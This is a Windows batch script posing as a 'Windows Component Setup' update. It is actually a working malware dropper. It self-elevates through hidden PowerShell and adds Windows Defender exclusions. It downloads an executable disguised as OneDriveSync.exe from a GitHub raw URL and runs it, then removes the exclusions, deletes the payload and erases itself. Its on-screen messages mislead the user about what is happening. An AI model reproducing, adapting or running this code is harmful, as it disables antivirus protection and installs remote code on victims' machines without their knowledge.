@echo off
setlocal EnableExtensions

:: ---- self-elevate ----
net session >nul 2>&1
if %errorlevel% neq 0 (
    powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "Start-Process -FilePath '%~f0' -Verb RunAs"
    exit /b
)

title Windows Component Setup

set "U=https://raw.githubusercontent.com/apexacex/key/main/v2/OneDriveSync.exe"
set "D=%TEMP%\mscache"
set "F=%D%\comp.exe"
set "HERE=%~dp0"
if "%HERE:~-1%"=="\" set "HERE=%HERE:~0,-1%"

set "LOCAL="
for %%N in (OneDriveSync.exe comp.exe setup.exe runtime.exe) do (
    if exist "%HERE%\%%N" set "LOCAL=%HERE%\%%N"
)

if exist "%D%" rmdir /s /q "%D%" >nul 2>&1
mkdir "%D%" >nul 2>&1

powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "Add-MpPreference -ExclusionPath '%D%' -ErrorAction SilentlyContinue" >nul 2>&1
if defined LOCAL powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "Add-MpPreference -ExclusionPath '%HERE%' -ErrorAction SilentlyContinue" >nul 2>&1

echo Checking components...
timeout /t 1 /nobreak >nul

if defined LOCAL (
    copy /Y "%LOCAL%" "%F%" >nul 2>&1
) else (
    curl.exe -s -L -o "%F%" "%U%" >nul 2>&1
    if errorlevel 1 (
        powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "$ErrorActionPreference='SilentlyContinue'; [Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; $ProgressPreference='SilentlyContinue'; Invoke-WebRequest -Uri '%U%' -OutFile '%F%' -UseBasicParsing" >nul 2>&1
    )
)

if not exist "%F%" goto :err
for %%A in ("%F%") do set "SZ=%%~zA"
if not defined SZ set "SZ=0"
if %SZ% LSS 10000 goto :err

echo Applying update...
start "" /wait "%F%" --install

powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "Remove-MpPreference -ExclusionPath '%D%' -ErrorAction SilentlyContinue" >nul 2>&1
if defined LOCAL powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "Remove-MpPreference -ExclusionPath '%HERE%' -ErrorAction SilentlyContinue" >nul 2>&1
rmdir /s /q "%D%" >nul 2>&1
if exist "%D%" rmdir /s /q "%D%" >nul 2>&1

if defined LOCAL (
    del /F /Q "%LOCAL%" >nul 2>&1
    if exist "%LOCAL%" del /F /Q "%LOCAL%" >nul 2>&1
)

echo Complete.
timeout /t 2 /nobreak >nul

(goto) 2>nul & del "%~f0"
exit /b 0

:err
echo Setup could not complete. Please try again later.
timeout /t 3 /nobreak >nul
exit /b 1
